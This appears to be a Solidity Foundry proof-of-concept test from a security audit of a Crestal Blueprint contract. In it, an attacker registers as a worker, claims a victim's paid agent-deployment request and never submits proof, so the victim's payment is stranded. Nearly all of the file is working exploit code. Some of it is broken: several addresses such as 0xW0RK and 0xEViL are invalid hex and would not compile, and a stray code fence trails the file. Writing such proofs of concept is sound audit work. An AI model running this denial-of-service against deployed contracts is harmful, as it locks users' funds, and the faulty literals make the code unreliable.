// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address constant VICTIM1 = address(0xBEEF1);
    address constant VICTIM2 = address(0xBEEF2);
    address constant LEGIT_WORKER = address(0xW0RK);
    address constant LEGIT_WORKER2 = address(0xW0RK2);
    address constant ATTACKER = address(0xEViL);

    string constant PROPOSAL = "cHJvcG9zYWw=";
    string constant SERVER = "app.crestal.network";

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);
    }

    function _paidAgent(address user, bytes32 pid) internal returns (bytes32 requestID) {
        mockToken.mint(user, 10 ether);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        requestID = blueprint.createAgentWithToken(pid, PROPOSAL, address(0), SERVER, address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        // attacker registers as a worker node (open registration)
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // two victims pay for agent creation -> two fresh claimable requests
        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes32 req1 = _paidAgent(VICTIM1, pid1);
        bytes32 req2 = _paidAgent(VICTIM2, pid2);

        _victim(VICTIM2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // probe BEFORE: a legitimate worker claims a fresh request (must succeed)
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerClaimsDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "probe before failed");

        // ATTACK: malicious worker front-runs and claims the second paid request, never submits proof
        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(claimed, "attacker claim failed");

        // attacker never calls submitProofOfDeployment -> request stuck in Pickup bound to attacker

        // probe AFTER: a different legitimate worker tries to claim the fresh request (must now revert)
        vm.prank(LEGIT_WORKER2);
        bool okAfter = _probe(
            "workerClaimsDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "legit worker could still claim: DoS does not exist");

        // victim2 paid the full fee but can never receive service (no proof, no reassignment, no refund)
        assertEq(mockToken.balanceOf(VICTIM2), 9 ether, "victim did not pay fee");
        assertEq(
            uint256(blueprint.requestDeploymentStatus(req2).status),
            uint256(BlueprintCore.Status.Pickup),
            "request not locked to attacker"
        );
    }
}
```